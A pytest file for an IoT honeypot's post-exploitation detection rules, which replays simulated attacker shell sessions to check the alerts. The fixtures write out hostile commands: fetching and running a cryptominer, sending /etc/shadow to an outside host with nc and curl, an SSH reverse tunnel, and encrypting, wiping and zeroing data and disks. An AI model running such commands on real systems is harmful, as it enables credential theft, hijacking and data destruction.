"""
HoneyBot-IoT — advanced post-exploitation detections (intel.rules.advanced_post_exploitation).

    CRYPTOMINING      miner dropped / mining-pool command   -> T1496
    DATA_EXFILTRATION sensitive files staged + sent out      -> T1041 / T1048
    TUNNELING_PIVOT   SSH tunnel / proxy / pivot             -> T1572 / T1090
    DATA_DESTRUCTION  wipe / ransomware-style commands       -> T1485 / T1486

All four are detected from the post-login command stream, so each test drives a session
through a shell command chain and checks the rule output.
"""
import os
import sys
import uuid

import pytest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from test_v07 import needs_db          # noqa: E402

ADV_TYPES = ["CRYPTOMINING", "DATA_EXFILTRATION", "TUNNELING_PIVOT", "DATA_DESTRUCTION"]


def _ip():
    return f"198.22.{uuid.uuid4().int % 250}.{uuid.uuid4().int % 250}"


def test_advanced_types_are_mapped_everywhere():
    from intel.mitre import TECHNIQUES_BY_TYPE, NAMES
    from ml.features import TYPE_TO_CLASS
    from ml.narrator import ADVICE
    import yaml
    cfg = yaml.safe_load(open(os.path.join(os.path.dirname(__file__), "..", "alerts", "alerts.yaml"),
                              encoding="utf-8"))
    for t in ADV_TYPES:
        assert TECHNIQUES_BY_TYPE[t] and all(i in NAMES for i in TECHNIQUES_BY_TYPE[t]), t
        assert t in TYPE_TO_CLASS and t in ADVICE and t in cfg["types"], t


def _run(ip, commands):
    from common.db import Session, flush
    from intel import rules
    s = Session("SSH", "smartlock", ip, 45000, 22)
    for c in commands:
        s.event("command", command=c)
    s.close()
    flush(10)
    return {d["attack_type"]: d for d in rules.advanced_post_exploitation() if d["ip"] == ip}


@needs_db
def test_cryptomining_detected():
    got = _run(_ip(), ["sh", "wget http://1.2.3.4/xmrig -O /tmp/x", "chmod +x /tmp/x",
                       "/tmp/x -o stratum+tcp://pool.supportxmr.com:443 -u wallet --donate-level 1"])
    assert "CRYPTOMINING" in got and got["CRYPTOMINING"]["severity"] == "HIGH"


@needs_db
def test_data_exfiltration_detected():
    got = _run(_ip(), ["sh", "cat /etc/shadow",
                       "tar czf - /etc/passwd /etc/shadow | nc 1.2.3.4 9001",
                       "curl -T /etc/shadow http://1.2.3.4/up"])
    assert "DATA_EXFILTRATION" in got and got["DATA_EXFILTRATION"]["severity"] == "HIGH"


@needs_db
def test_tunneling_pivot_detected():
    got = _run(_ip(), ["sh", "ssh -R 4444:127.0.0.1:22 attacker@1.2.3.4", "proxychains nmap -sT 10.0.0.0/24"])
    assert "TUNNELING_PIVOT" in got and got["TUNNELING_PIVOT"]["severity"] == "HIGH"


@needs_db
def test_data_destruction_detected():
    got = _run(_ip(), ["sh", "openssl enc -aes-256-cbc -in /data/readings.db -out /data/readings.db.enc -k K",
                       "rm -rf /var/log/*", "dd if=/dev/zero of=/dev/mmcblk0 bs=1M count=16"])
    assert "DATA_DESTRUCTION" in got and got["DATA_DESTRUCTION"]["severity"] == "CRITICAL"


@needs_db
def test_benign_shell_is_not_flagged():
    got = _run(_ip(), ["sh", "ls -la", "uname -a", "cat /proc/cpuinfo", "ps aux"])
    assert all(t not in got for t in ADV_TYPES), "benign discovery wrongly flagged as an advanced attack"
